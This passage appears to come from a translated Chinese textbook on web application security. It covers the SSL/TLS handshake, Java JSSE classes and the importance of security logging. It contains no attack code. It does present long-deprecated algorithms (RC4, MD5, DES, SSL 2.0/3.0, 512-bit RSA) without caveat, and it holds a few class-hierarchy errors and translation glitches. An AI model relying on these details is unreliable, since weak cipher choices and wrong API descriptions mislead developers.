我们已经了解，静态数据在存储于系统时需要受到保护，但同样重要的是要明白，数据会被用户频繁访问，因此这些数据会在网络上传输。意图窃取敏感信息的攻击者自然会采取措施在网络上嗅探数据，并破坏通过网络传输的数据的机密性或完整性。必须保护通过网络传输的敏感信息。通过公共和私有网络发送的数据，以及使用简单网络监控工具的坚决攻击者，可以轻松获取正在通过线路传输的信息。这些信息可能包含用户名、密码、信用卡信息、加密密钥等等。这种攻击类型（攻击者嗅探网络流量并获取信息）被称为中间人攻击。在这种情况下，保护要求是传输敏感信息的链路必须被加密，以确保通过网络传输的信息在传输过程中无法被嗅探。

#### 8.4.1 安全套接层/传输层安全协议的历史

Web 应用程序安全传输的标准实现是使用传输层安全协议（TLS）。TLS 以前称为安全套接层（SSL）。Netscape 开发 SSL 的目的是在 Internet 上传输私密信息。SSL 在其操作中使用两个密钥：公钥和私钥。SSL 在数字证书的帮助下实现。SSL 为客户端与服务器交互提供加密链路。SSL 版本 1.0 由 Netscape 开发，版本 2.0 于 1995 年发布，但被发现存在多个方面的缺陷，从而导致于 1996 年创建了版本 3.0。互联网工程任务组（IETF）接管了 SSL，并将其称为 TLS，该协议被采纳为标准。1999 年，包括 Visa、MasterCard 和 American Express 在内的所有主要支付品牌以及多家金融机构公开宣布，应将 SSL/TLS 采纳为电子商务交易的安全措施。受 SSL/TLS 保护的用于访问 Web 应用程序的流量将通过超文本传输协议安全版（HTTPS）进行，而不是通过未加密的常规 HTTP 协议。

为在网络上提供信息的安全传输，SSL/TLS 使用一组加密流程。SSL/TLS 本质上是用于 Internet 通信的标准 TCP/IP 套接字协议的安全增强。安全套接层本质上被添加到标准 TCP/IP 协议栈的传输层和应用层之间，如图 8.13 所示。与 SSL 最常一起使用的 Web 应用程序是超文本传输协议（HTTP），即 Internet 网页的协议。

##### 8.4.1.1 SSL/TLS 握手过程

SSL/TLS 在各个阶段使用多种不同的加密流程来实现安全数据传输。例如，SSL 使用公钥加密来提供身份验证，并使用密钥加密和数字签名来保障信息和隐私安全。通信 over



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_219_0.png)

图 8.13 TCP/IP 协议栈中的 SSL/TLS。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_219_1.png)

图 8.14 SSL/TLS 握手过程。

SSL/TLS 本质上始于客户端与服务器之间的一系列信息交换。这一系列信息交换称为 SSL 握手。SSL/TLS 握手确保协商加密套件、身份验证以及就建立信息安全的加密算法达成一致。

在 SSL 数据传输模式下，两个系统（即客户端和服务器）之间交换一系列消息。图 8.14 举例说明了该序列及每个步骤中的详细信息。

获取 SSL/TLS 证书：Web 应用程序供应商或组织将使用证书签名请求从证书提供商处获取证书。该请求包含 Web 应用程序/Web 站点的名称、联系电子邮件地址和公司信息。证书提供商在审查后将签署该请求，从而生成公开证书。当用户连接到 Web 应用程序/Web 站点时，在握手过程中将公开证书提供给浏览器。证书包含证书签发对象的 Web 站点/Web 应用程序详细信息、组织名称、证书序列号、证书类别、证书提供商以及证书的有效期。

- **步骤 1—客户端发起：** 客户端发起一个 SSL/TLS 请求，其中包括 SSL 版本和支持的加密套件列表。此步骤通常在 SSL/TLS 术语中称为 ClientHello。加密套件信息还包括加密算法和密钥大小。例如，TLS_RSA_WITH_RC4_128_MD5 是一个加密套件。用于密钥交换和证书验证的算法是 RSA 算法。在此情况下，用于加密消息的加密算法是 RC4。MD5 算法用于验证消息内容。

- **步骤 2—服务器确认：** 收到客户端请求后，服务器选择客户端和服务器都支持的最高版本的 SSL/TLS 和最合适的加密套件，并将此信息返回给客户端。此步骤在 SSL/TLS 术语中称为 ServerHello。

- **步骤 3—发送证书：** 可选地，服务器将证书（甚至证书链）发送给客户端。如果发送的是证书链，则它从服务器的公钥证书开始，以证书颁发机构的根证书结束。如果服务器需要身份验证，此步骤就变得至关重要。此步骤在 SSL/TLS 术语中称为 certificate。

- **步骤 4—请求证书：** 这是一个可选步骤。但是，如果由于身份验证要求而强制执行步骤 3，则服务器需要对客户端进行身份验证，并向客户端发送证书请求。此步骤在 SSL/TLS 术语中称为 certificate request。

- **步骤 5—服务器密钥交换：** 当上述步骤 3 中发送的公钥信息不足以进行密钥交换时，服务器将向客户端发送服务器密钥交换消息。

- **步骤 6—服务器就绪：** 现在，服务器向客户端指示其初始协商消息已成功完成。此步骤在 SSL/TLS 术语中称为 ServerHello Done。

- **步骤 7—发送证书：** 如果服务器已如步骤 4 所示从客户端请求证书，则客户端将发送其证书链，就像服务器在步骤 3 中所做的那样。此步骤在 SSL/TLS 术语中称为 certificate。

- **步骤 8—客户端密钥交换：** 客户端将生成用于创建对称加密密钥的信息。对于 RSA，客户端随后使用服务器的公钥加密此密钥信息并将其发送到服务器。

- **步骤 9—证书验证：** 当客户端如步骤 7 所述出示证书时，将发送此消息，这是可选的，因为它取决于步骤 3。其目的是允许服务器完成对客户端的身份验证过程。使用此消息时，客户端将发送使用加密哈希函数数字签名的信息。当服务器使用客户端的公钥解密此信息时，服务器将能够对客户端进行身份验证。

- **步骤 10—更改加密规范：** 在此步骤中，客户端向服务器发送一条消息，指示其切换到加密模式。

- **步骤 11—服务器端握手已建立：** 在此步骤中，客户端向服务器指示其已准备好开始安全数据通信。

- **步骤 12—更改加密规范：** 现在，轮到服务器向客户端发送消息，要求其切换到加密通信模式。

- **步骤 13—服务器端握手已建立：** 服务器告诉客户端其已准备好开始安全数据通信。这表明 SSL 握手已完成。

- **步骤 14—加密数据交换：** 此后，客户端和服务器开始使用在步骤 1 和 2 中协商的对称加密算法和加密哈希函数进行通信，以及使用客户端在步骤 8 中发送到服务器的密钥。

- **步骤 15—关闭：** 在通信过程结束时，每一方都将发送 close_notify 消息以通知对等方连接已关闭。

##### 8.4.1.2 安全传输的 Web 应用程序实施最佳实践

以下是 Web 应用程序应遵循的一些重要实施实践：

- SSL/TLS 需要部署用于交换所有敏感信息，如用户名、密码、信用卡信息、医疗保健信息等。
- 需要为 Web 应用程序的密钥传输和交换建立加密传输。
- 建议为银行应用程序和电子商务应用程序等高风险 Web 应用程序部署来自证书提供商（也称为证书颁发机构 (CA)）的强证书。

### 8.5 用于安全数据传输的 Java 安全套接字扩展

我们已经知道，安全套接字层 (SSL) 和传输层安全 (TLS) 协议旨在帮助保护数据在跨网络传输过程中的隐私和完整性。我们还指出，SSL 和 TLS 协议旨在帮助保护数据在传输过程中的隐私和完整性。为了在 Java 环境中实现此目标，Java 安全套接字扩展 (JSSE) 已被设计用于在开发 Java 应用程序期间保护 Internet 通信。JSSE 为 Java 版本的 SSL 和 TLS 协议提供了一个广泛的框架和实施策略，并包含多种安全相关功能——数据加密、服务器身份验证、消息完整性和可选的客户端身份验证。使用 JSSE 类和框架，应用程序开发人员可以在任何两个系统之间构建安全可靠的信息传输通道。为简洁起见，我们将这两个系统区分为客户端和服务器。在 TCP/IP 上运行任何应用程序协议（如超文本传输协议 (HTTP)、Telnet 或 FTP）的客户端和服务器是此数据传输的参与者。

对于安全应用程序开发人员，JSSE 既提供 API 框架，也提供该 API 的实现。此 JSSE API 的优点在于，它补充了由 java.security 和 java.net 包定义的“核心”网络和加密服务，通过

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_222_0.png)

图 8.15 JSSE 实现的提供程序架构。

提供诸如扩展网络套接字类、信任管理器、密钥管理器、SSLContexts 以及用于封装套接字创建行为的套接字工厂框架等功能和特性。开发人员还应注意，这些 API 还能够支持 SSL 版本 2.0 和 3.0 以及 TLS 1.0。这些安全传输协议封装了普通的双向流套接字，并透明地支持身份验证、加密和完整性保护。

如前所述，Java SE 6 平台的 JSSE 组件也基于 JCA/JCE 框架或扩展中所见的相同设计原则。用于加密相关安全组件的此框架允许它们具有实现独立性，并且在可能的情况下，还具有算法独立性。同样，JSSE 使用 JCA 中定义的提供程序架构，使应用程序开发人员能够轻松快速地实现应用程序设计的安全传输。JSSE 的提供程序架构如图 8.15 所示。

#### 8.5.1 JSSE 的功能

JSSE 库是一种 100% 纯 Java 实现，包括以下一些重要功能：对 SSL 版本 2.0 和 3.0、TLS 1.0 及更高版本的 API 支持，以及 SSL 3.0 和 TLS 1.0 的实现。它们包括可以实例化以创建安全通道的类，例如 SSLSocket、SSLServerSocket 和 SSLEngine，并提供对客户端和服务器身份验证的支持，这是正常 SSL 握手的一部分。更重要的是，它们提供对在 SSL 协议中封装的 HTTP（即 HTTPS）的支持，这允许使用 HTTPS 访问 Web 页面等数据，并提供对加密套件中常用的多种加密算法的支持。





表 8.3 作为 JSSE 一部分的可用加密算法

| 加密算法 | 加密过程 | 密钥长度（位） |
|---|---|---|
| RSA | 身份验证和密钥交换 | 512 及更大 |
| RC4 | 批量加密 | 128<br>128（40 有效） |
| DES | 批量加密 | 64（56 有效）<br>64（40 有效） |
| Triple DES | 批量加密 | 192（112 有效） |
| AES | 批量加密 | 256<br>128 |
| Diffie-Hellman | 密钥协商 | 1024<br>512 |
| DSA | 身份验证 | 1024 |

#### 8.5.2 密码学和 JSSE

如前所述，数据的安全传输还包括在客户端传输前加密数据以及在服务器端解密，反之亦然。因此，JSSE 需要与 Java 安全的其他方面（即 JCA 和 JCE）保持完美同步。表 8.3 说明了 JSSE 的加密功能。

#### 8.5.3 JSSE 的核心类和接口

##### 8.5.3.1 SocketFactory 和 ServerSocketFactory 类

核心 JSSE 类属于两个包---javax.net 和 javax.net.ssl。两个最重要的类是 SocketFactory 和 ServerSocketFactory 类。javax.net.SocketFactory 类是一个抽象类，用于创建“客户端套接字”。它必须由其他工厂子类化，以创建客户端套接字的特定子类，从而为添加公共套接字级功能提供一般框架。有许多 createSocket() 方法可帮助在客户端系统上创建适当的套接字。javax.net.ServerSocketFactory 类与 SocketFactory 类非常类似；但是，它专门用于创建“服务器套接字”。同样，有许多 createSocket() 方法可帮助在服务器系统上创建适当的套接字。

##### 8.5.3.2 SSLSocketFactory 和 SSLServerSocketFactory 类

这些类表示安全套接字工厂。它们是 javax.net.ssl 包的一部分，并有助于创建适当的工厂对象。SSLSocketFactory 类是 javax.net.SocketFactory 的抽象子类，并扩展 java.net.Socket 类。安全套接字工厂封装了在创建时创建和配置安全客户端套接字的详细信息。这包括身份验证密钥、对等证书验证、启用的密码套件等等。同样，javax.net.ssl.SSLSocketFactory 类与 SSLSocketFactory 类类似。该类扩展 javax.net.SocketFactory 类，正如名称所示，该类专门用于创建服务器套接字。

##### 8.5.3.3 SSLSocket 和 SSLServerSocket 类

javax.net.ssl.SSLSocket 类是标准 Java java.net.Socket 类的子类。此类的优点在于它支持所有标准套接字方法，并提供特定于安全套接字的其他方法。此类的实例是 SSLSocket。它们封装了其创建所在的 SSLContext。开发人员需要使用适当的 API 来控制套接字实例的安全套接字会话创建。

同样，javax.net.ssl.SSLServerSocket 类与 SSLSocket 类类似，并专门用于创建服务器 SSL 套接字。两个类中都有许多方法有助于在 SSLSocket 和 SSLServerSocket 之间建立 SSL 握手和信息传输。常用方法如下：

- **getEnabledProtocols()/setEnabledProtocols()**—启用协议的获取器和设置器。获取器返回当前由新接受的连接启用的协议名称，而设置器控制哪些特定协议由接受的连接启用。
- **getEnabledCipherSuites()/setEnabledCipherSuites(String[] suites)**—启用密码套件的获取器和设置器。获取器返回当前由新接受的连接启用的密码套件列表，而设置器设置由接受的连接启用的密码套件。
- **getEnableSessionCreation()/setEnableSessionCreation(Boolean flag)**—启用会话创建的获取器和设置器。如果从此服务器套接字创建的套接字可以建立新的 SSL 会话，则获取器返回 true；设置器控制是否可以从此服务器套接字创建的套接字建立新的 SSL 会话。
- **getNeedClientAuth()/setNeedClientAuth(Boolean need)**—客户端授权管理的获取器和设置器。如果新接受的服务器模式 SSLSocket 将需要客户端身份验证，则获取器返回 true；设置器控制接受的服务器模式 SSLSocket 是否最初配置为要求客户端身份验证。
- **getUseClientMode()/setUseClientMode(Boolean model)**—客户端模式管理的获取器和设置器。如果接受的连接将处于 SSL 客户端模式，则获取器返回 true；设置器控制接受的连接是处于（默认）SSL 服务器模式还是 SSL 客户端模式。
- **getWantClientAuth()/setWantClientAuth(Boolean want)**—客户端身份验证的获取器和设置器。如果新接受的服务器模式连接将请求客户端身份验证，则获取器返回 true；设置器控制接受的服务器模式 SSLSocket 是否最初配置为请求客户端身份验证。

以下是特定于 SSLSocket（客户端套接字）的一些方法：

getSSLParameters()/setSSLParameters(SSLParameters params)—管理 SSL 参数的获取器和设置器。获取器检索此 SSLSocket 生效的 SSLParameters，而设置器方法将 SSLParameters 应用于此客户端套接字。

addHandshakeCompletedListener(HandshakeCompletedListener listener) 方法注册一个事件监听器，以接收此连接上 SSL 握手已完成的通知，而 removeHandshakeCompletedListener(HandshakeCompletedListener listener) 方法移除先前注册的握手完成监听器。

##### 8.5.3.4 SSLEngine 类

此新抽象中的核心类是 javax.net.ssl.SSLEngine，它是一个非阻塞 I/O SSLEngine。该引擎本质上封装了一个 SSL/TLS 状态机，并纯粹在入站和出站字节缓冲区通道上操作。我们使用图 8.16 中的简单状态图来表示这一点。

- 应用程序在应用程序缓冲区中提供未加密的明文数据，并将其传递给 SSLEngine。
- SSLEngine 处理缓冲区中的数据（或任何握手数据）以生成 SSL/TLS 编码数据，并将其放置在与应用程序关联的网络缓冲区中。
- 应用程序随后适当地将网络缓冲区的内容传输到其对等方。
- 在从其对等方（通过传输）接收 SSL/TLS 编码数据后，应用程序将数据放入网络缓冲区并将其传递给 SSLEngine。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_225_0.png)

图 8.16 SSLEngine 类的状态图。

SSLEngine 处理网络缓冲区的内容以生成握手数据或应用程序数据。

要创建 SSLEngine，开发人员需要使用 SSLContext.createSSLEngine() 方法。然后，开发人员必须将引擎配置为客户端或服务器，并配置诸如要使用哪些密码套件以及是否要求客户端身份验证等参数。SSLEngine 有两个方法，wrap() 和 unwrap()，负责生成和消耗网络数据。在初始握手期间，wrap() 和 unwrap() 方法生成和消耗握手数据，应用程序负责传输数据。wrap() 和 unwrap() 序列会重复，直到握手完成。SSLEngine 的每个操作都会生成一个 SSLEngineResult——NEED_UNWRAP、NEED_WRAP 或 FINISHED——SSLEngineResult.HandshakeStatus 字段用于确定下一步需要执行什么操作以推进握手。如果该字段设置为 NEED_UNWRAP，则调用 unwrap() 方法。或者，如果该字段设置为 NEED_WRAP，则调用 wrap() 方法。

#### 8.5.4 支持类和接口

SSLContext 是 javax.net.ssl 包中最重要的类之一，也是一个关键类，因为 SSLContext 对象用于创建最重要的对象——SSLSocketFactory、SSLServerSocketFactory 和 SSLEngine。TrustManager 和 TrustManagerFactory 是另外两个支持类/接口。

##### 8.5.4.1 SSLContext 类

如前所述，javax.net.ssl.SSLContext 是安全套接字协议实现的引擎类。SSLContext 类的实例充当 SSLSocketFactory 和 SSLEngine 的工厂。此 SSLContext 对象保存在此上下文下创建的所有对象之间共享的所有状态信息。每个 SSLContext 实例通过其 init() 方法进行配置，借助其执行身份验证所需的密钥、证书链和受信任的根 CA 证书。此配置以密钥管理器和信任管理器的形式提供。这些管理器为上下文支持的密码套件的身份验证和密钥协商方面提供支持。目前，仅支持基于 X.509 的管理器。

##### 8.5.4.2 TrustManager 接口

要验证安全套接字对等方的远程身份，需要使用一个或多个 TrustManager 初始化 SSLContext 对象。TrustManager 应确定所呈现的身份验证凭据是否可信。如果凭据不可信，连接将被终止。通常，有一个支持基于 X.509 公钥证书（例如 X509TrustManager）的身份验证的单一信任管理器。某些安全套接字实现还可能支持基于其他机制（共享密钥、Kerberos 等）的身份验证。TrustManager 实例可以通过使用 TrustManagerFactory 创建，也可以通过提供此接口的具体实现来创建。





##### 8.5.4.3 TrustManagerFactory 类

javax.net.ssl.TrustManagerFactory 是一个引擎类，用于提供基于提供程序的服务，并作为一种或多种 TrustManager 对象类型的工厂。由于它是基于提供程序的，因此可以实现和配置其他工厂，以提供其他或备用的信任管理器，这些信任管理器可提供更复杂的服务或实现特定于安装的身份验证策略。

##### 8.5.4.4 KeyManager 接口

我们已在概述中指出，要向远程对等方进行身份验证，需要使用一种或多种 KeyManager 对象初始化 SSLContext 对象。通过使用内部默认上下文（例如，由 SSLSocketFactory.getDefault() 或 SSLServerSocketFactory.getDefault() 创建的 SSLContext），可以创建默认 KeyManager。通常，有一个支持基于 X.509 公钥证书的身份验证的密钥管理器。某些安全套接字实现还可能支持基于其他机制（如共享密钥、Kerberos 等）的身份验证。KeyManager 实例可以通过使用 KeyManagerFactory 创建，也可以通过提供 KeyManager 接口的具体实现来创建。

##### 8.5.4.5 KeyManagerFactory 类

javax.net.ssl.KeyManagerFactory 是一个引擎类，用于提供基于提供程序的服务，并作为一种或多种 KeyManager 对象类型的工厂。SunJSSE 提供程序实现了一个工厂，该工厂可以返回基本的 X.509 密钥管理器。由于它是基于提供程序的，因此可以实现和配置其他工厂，以提供其他或备用的密钥管理器。

### 8.6 总结

本章首先介绍了密码学。我们探讨了密码学的发展历程，从罗马帝国和世界大战到当今具有计算维度的密码学实现。还探讨了一些有助于理解密码学及其相关概念的常见术语和定义。讨论了两种重要的密码学实现类型，即对称密码学和非对称密码学方法。我们对比了这两种密码学实现，并突出了它们各自的优缺点。对称加密由两种类型的密码组成：分组密码和流密码。探讨了分组密码实现中存在的加密模式，如已知明文、已知密文、生日攻击，并深入分析了上述密码攻击成功的原因。随后，我们通过研究一些用于保护存储中数据的流行加密算法，探索了 Web 应用程序密码学领域，接着讨论了 Web 应用程序中密码学的一些有缺陷的实现，深入了解了 Web 应用程序密码学的一些最佳实践，并探讨了与组织存储或传输的敏感数据加密相关的安全合规性和监管要求。从 Java 术语来看，详细讨论了 Java 加密架构 (JCA) 和 Java 加密扩展 (JCE)，我们深入探讨了多个安全类、接口和方法，并详细了解了为 Java Web 应用程序实现密码学的方法。在探讨了静态数据的密码学实现后，全面探讨了传输中数据的密码学。深入探讨了 SSL/TLS 的发展及其握手过程，随后深入讨论了 Java 安全套接字扩展 (JSSE) 及相关类、方法和接口。

## 第 9 章
## 有效的应用程序监控：Web 应用程序的安全日志记录

Web 应用程序的日志记录和管理变得非常重要，因为日志可以揭示许多方面，包括安全攻击、入侵、黑客攻击等。因此，出于安全目的的日志记录已成为当务之急。日志记录是一项 I/O 密集型操作，对性能和成本有重大影响。应用程序开发人员需要适当选择日志记录选项，以便在成本、性能以及政府和工业机构的政策之间取得平衡。Java 平台提供了全面的日志记录 API，可帮助应用程序开发人员适当建模日志记录要求，将其分类为特定的严重级别，并在适当格式化和本地化后发布。

### 9.1 Web 应用程序日志记录的重要性——入门

#### 9.1.1 日志记录和日志管理概述

日志记录操作可以定义为记录系统或网络中发生的特定事件的机制。全世界的组织每天都有多个系统、应用程序和网络在执行业务功能。日志包含作为业务流程活动一部分，在系统或网络中按时间顺序发生的一组特定事件的记录。例如，防火墙会记录特定主机或 IP 范围的数据包丢弃信息。另一个例子是目录服务器，它会记录用户访问系统失败的情况。日志传统上用于故障排除。支持人员使用网络设备、操作系统和应用程序日志来排查对其运营产生不利影响的特定问题。日志还用于检查组织网络中特定设备或装置的健康状况或状态。例如，如果组织有一台需要最大运行时间的关键任务服务器，管理员或应用程序会持续监控日志，如果该服务器出现可能停机的迹象，就会发出警报，并主动调查并随后修复。然而，在典型的企业场景中，组织中部署了数百个系统，每个系统都会为与系统相关的特定活动生成日志。所有这些系统的日志文件通常会非常频繁地达到数 GB 的信息量。此外，管理这些日志并主动响应任何异常活动已成为一项重大挑战。

日志管理是一种概念，主张通过收集、集中存储和聚合、关联以及分析等方法来管理大量多样的系统日志（来自各种系统）。虽然我们讨论了日志记录在故障排除和确定网络中系统状态方面的实用性，但我们认为日志也是安全方面的宝贵资源。因此，我们将日志记录和日志管理作为 Web 应用程序全面安全实践的一个主要方面来介绍。作为一种实践，日志管理与其他 IT 基础架构管理实践并无不同。组织需要制定一套明确的政策和程序，以设定对日志管理活动的期望。例如，如果组织的目标主要侧重于安全，那么日志管理过程需要通过应用程序生成的日志，向组织提供详细的安全信息。

收集和聚合也是日志管理的重要方面。收集本质上是指在给定环境中汇总特定系统的日志。聚合是将特定环境中从多个系统收集的日志合并的过程/活动。组织应致力于构建集中式日志系统，以收集和聚合环境中所有系统的日志。这将确保日志能够得到更有效的保护，并且在需要时始终可用于分析。

#### 9.1.2 出于安全目的的日志记录——当务之急

日志记录已被广泛用于故障排除和确定特定系统的状态。然而，多年来，日志已被广泛用于安全以及法规和合规目的。安全是日志记录的主要动机之一，因为系统日志通过特定系统的日志，提供了关于安全漏洞或可能的安全漏洞的宝贵信息。例如，如果组织怀疑其系统遭受恶意软件攻击，可以查看防火墙日志，检查可能被允许的流量。随后，可以查看入侵防御系统 (IPS) 日志，以测试流量是被 IPS 允许还是被系统丢弃。之后，可以检查防病毒解决方案和系统的日志，以验证组织网络中是否发生了特定恶意软件的爆发。检查基于 Web 的恶意软件攻击的另一个示例是查看 HTTP 请求中的“User-Agent”字符串标头。如果它包含各种不一定对应已知浏览器的 User-Agent 字符串，则表明发生了恶意软件爆发。

日志通常充当安全实践中的侦测控制。例如，当组织想要调查数据泄露时，第一个来源（可能也是唯一来源）可能是系统日志的形式。会检查日志以检测数据泄露的来源和原因。在某些情况下，日志记录也充当预防性控制。例如，如果攻击者将恶意软件传输到网络中，并且防火墙日志显示与恶意软件流量匹配的签名，那么相应团队的快速行动可以防止恶意软件在组织网络中传播和造成破坏。





可能作为某个序列或业务流程一部分而发生的一系列按时间顺序排列的事件，被称为 _审计跟踪_。_审计跟踪_ 这一术语通常用于金融领域，用于表达一系列事件的文档化记录。然而，这一概念同样适用于安全领域，因为此类事件具有被维护的特定时间顺序，而每个系统的日志则作为事件发生的文档记录。

#### 9.1.3 Web 应用程序安全日志的必要性

Web 应用程序，如同网络中的任何其他系统一样，需要能够生成有用的安全日志。安全日志是在发生泄露或疑似被攻破时调查的主要来源。此外，关键任务 Web 应用程序需要生成安全日志，这些日志会被主动监控，以确保即使是最轻微的安全异常也能被识别并主动调查。例如，如果攻击者正试图通过暴力破解密码来绕过应用程序的身份验证机制，并且 Web 应用程序记录了此类访问尝试，那么监控此类安全事件的团队可能会查明用户的详细信息。另一个例子是，如果来自某个 IP 源的大量流量包含带有 JavaScript XSS 向量的请求，那么很明显，该向量的源一直在针对应用程序尝试 XSS 攻击。

Web 应用程序安全日志操作常常因其庞大的数据量和性能开销而被视为开销和不必要的。Web 应用程序的日志可能在几天内就达到数千兆字节的数据量。然而，必须注意的是，有效的 Web 应用程序日志记录是检测 Web 应用程序中任何泄露或潜在泄露的唯一解决方案。

虽然被攻破是 Web 应用程序日志背后的推动因素之一，但 Web 应用程序日志也有助于检测应用程序安全功能中的缺陷。例如，通过分析 Web 应用程序的请求和响应日志，组织可能能够发现其输入验证系统中的缺陷。如果测试请求包含 XSS 向量，并且响应返回 HTTP 200 OK，那么该应用程序的输入验证可能较弱。可以进一步调查该问题，以检查应用程序中可能的验证缺陷。同样，如果正在对应用程序进行 SQL 注入测试，并且返回的错误是 HTTP 500 内部服务器错误，那么很可能是构造的 SQL 查询正在被解析，且验证可能不足。

有人认为，如果组织在网络上部署了入侵检测系统（IDS）或入侵防御系统（IPS），则不需要 Web 应用程序日志，因为它会捕获流量，并根据检测到的任何违禁网络流量发出警报，从而起到日志机制的相同作用。然而，这种方法的有效性备受争议。首先，像 IDS 和 IPS 这样的基于网络的设备传统上设计为在 TCP/IP 层工作；然而，HTTP 流量位于协议栈的最高层。这可能导致无法有效捕获复杂的 HTTP 请求和响应详细信息，包括 HTTP 方法、Cookie、JavaScript、XML 等信息。这种方法的另一个主要缺点是，IDS/IPS 将网络流量作为转储捕获，而不筛选特定细节，而这些细节可以作为 Web 应用程序日志系统的一部分进行设计和配置。当 HTTP 流量被加密时，在网络层无法解密，因此使得 IPS/IDS 成为应用程序日志记录的无效替代方案。

### 9.2 为 Web 应用程序开发安全日志机制

#### 9.2.1 Web 应用程序安全日志的组成部分

我们已经了解到，Web 应用程序安全日志是 Web 应用程序安全实施的一个重要方面。Web 应用程序需要被设计和配置，以生成安全日志，向管理员和应用程序利益相关者提供有关应用程序在生产环境中部署期间发生的活动的详细信息。Web 应用程序的一些日志由 Web 服务器或应用程序服务器自动生成，但特定的基于策略的安全日志记录需要作为代码的一部分内置到 Web 应用程序中。Web 应用程序日志应捕获各种类型的信息。然而，必须注意的是，Web 应用程序要捕获的信息类型因应用程序而异。电子商务 Web 应用程序日志捕获的信息类型与互联网银行应用程序可能需要的信息类型不同。尽管要捕获的信息类型可能不同，但记录此类信息的概念基于同一组参数。它们如下：

- 请求和响应信息
- 访问控制信息
- 管理访问
- 错误和异常
- 对敏感信息的访问

##### 9.2.1.1 请求和响应信息

HTTP 请求和响应是客户端和服务器相互交互所使用的消息。有效的日志记录机制应捕获 HTTP 请求和响应信息，并将其收集到集中式日志系统中。Web 服务器日志通常不会提供关于服务器请求和响应的详细信息。它们提供的只是粗略信息，在调查泄露或潜在泄露时，这些信息可能对安全相关调查毫无用处。下面提供的摘录是常见日志格式规范（CLF），Apache 和 IIS 等服务器使用它进行日志记录：

```
122.XXX.XXX.XXX - - [12/Jan/2010:18:50:57 -0700] "GET /index.html HTTP/1.1" 200 10519 "-" "Mozilla/5.0 (Windows; U; Windows NT 6.1; en-US; rv:1.9.1.7) Gecko/20091221 Firefox/3.5.7"
```

应用程序必须固有地配置为记录 HTTP 请求和响应。通过记录详细的请求和响应头信息，可以确定传输到服务器并返回给客户端的信息。虽然记录此信息很有用，但也非常占用空间。这些日志必须经常归档（并可能压缩）。

##### 9.2.1.2 访问控制信息

经常可以看到，应用程序的某些用户是应用程序泄露或被攻破的肇事者。访问控制信息是日志记录中不可忽视的重要方面。以下是 Web 应用程序应记录的访问控制信息类型。

###### 9.2.1.2.1 无效访问尝试

用户的无效访问尝试需要由应用程序记录。如果用户多次尝试访问应用程序，那么很有可能该用户正在尝试暴力破解应用程序的身份验证系统，以获取对应用程序受保护资源的访问权限。记录此信息会提醒应用程序管理员，用户正在尝试强行绕过身份验证系统并获取对应用程序的访问权限。

###### 9.2.1.2.2 密码锁定、重置和更改

一旦用户达到无效访问尝试次数的一定限制，就必须激活密码锁定功能，要求用户联系管理员或回答一系列与用户身份相关的问题，然后才能重新激活用户帐户。重新激活过程称为密码重置。应用程序必须记录密码重置和密码锁定，作为有效日志记录策略的一部分。

某些 Web 应用程序实现了密码更改功能，要求用户定期更改密码。密码更改（而非更改后的密码本身）也需要记录，作为 Web 应用程序全面日志记录实施的一部分，以确保所有用户都符合密码更改要求。

###### 9.2.1.2.3 用户创建和删除

记录用户创建和删除信息很重要，因为这会带来严重的安全影响。例如，如果恶意管理员在应用程序中创建虚拟用户并能够攻破应用程序，那么有必要将此行为告知组织，这可以通过记录系统中新用户的创建来实现。某些应用程序还有一种系统，即应用程序的一个或多个其他用户批准新用户的创建。在这种情况下，批准的详细信息也必须记录，以构成完整的审计跟踪。同样，攻击者可能会删除应用程序中的用户帐户，这可能会给应用程序的合法用户带来极大的不便。记录此细节将为组织提供删除信息以及发起方、时间、日期等其他信息。

##### 9.2.1.3 管理操作

应用程序管理员被视为组织所谓“皇冠明珠”的守护者。他们是能够访问应用程序中敏感操作和权限的个人。他们通常能够创建、修改或删除用户，并能够访问用户活动信息以及应用程序中包含的其他敏感信息。但正如名言所说，“权力倾向于腐化，绝对的权力绝对腐化。”管理员也曾被知会从内部攻破应用程序，从而对组织产生更具毁灭性的影响。因此，应用程序记录管理员的全部活动非常重要。这提供了一个巨大的


这使管理员承担重大问责，并防止他们在关键任务应用程序和数据上为所欲为。常见的管理活动包括创建和删除用户、访问用户活动日志和报告、执行密码重置和账户激活、生成包含信用卡信息或用户个人信息等敏感信息的报告，等等。

##### 9.2.1.4 错误和异常

记录各种错误和异常是必要的。但是，存在某些带有安全影响的错误和异常，记录日志对此证明是一种非常有用的机制。例如，攻击者篡改特定 HTTP 请求中的参数，导致应用程序解析恶意数据但显示 HTTP 500 内部服务器错误。这种在应用程序中发生的异常，可以成为开发人员的教育工具，因为它有助于加强应用程序对当今野外存在的各种攻击的防御。记录应用程序中所有错误和异常以及用户会话标识符和异常发生时的用户身份信息是一种良好做法，以便追踪用户会话期间的任何恶意活动。

##### 9.2.1.5 访问敏感信息

应用程序的多个用户可以访问 Web 应用程序中包含的敏感信息。例如，会计和计费用户可以访问包含信用卡信息和/或用户特定信息的销售报告。在某些情况下，这些用户可能还需要对上述敏感信息拥有修改权限。在这种情况下，记录日志是绝对必要的，因为它确保这些用户采取的所有操作都被记录，并且用户需对其行为负责。如果发生敏感信息泄露，则通过使用日志，可以将泄露源追溯到特定个人或一组个人。

#### 9.2.2 Web 应用程序日志记录—需要记录的信息

虽然在 Web 应用程序安全日志中记录某些特定类型的活动很重要，但在这些日志中记录正确的细节更为重要。只有当日志包含进行主动调查以查明泄露或潜在泄露，或采取预防/纠正措施以解决潜在安全漏洞所需的必要信息时，日志才有用。例如，如果日志在记录用户执行恶意操作时未捕获用户名或用户计算机的 IP 地址，那么该日志将毫无价值。Web 应用程序安全日志需要捕获以下信息元素：

- 用户名/IP 地址详细信息
- 时间戳
- 事件类型
- 成功/失败指示
- 受影响资源或资产的名称/路径

##### 9.2.2.1 用户名/IP 详细信息

用户名是用户的主要身份识别形式。日志应捕获任何特定记录事件的用户名，以确保可以识别用户，并对任何对应用程序产生不利影响的安全事件追究其责任。在某些不需要身份验证的应用程序中，可以捕获 IP 地址以识别导致应用程序操作的计算机或网络。但是，IP 地址可能被伪造（冒充），不被视为一种非常强大的身份识别方法。在这种情况下，IP 地址可以辅以其他参数，例如 user-agent（浏览器）和操作系统详细信息。

##### 9.2.2.2 时间戳

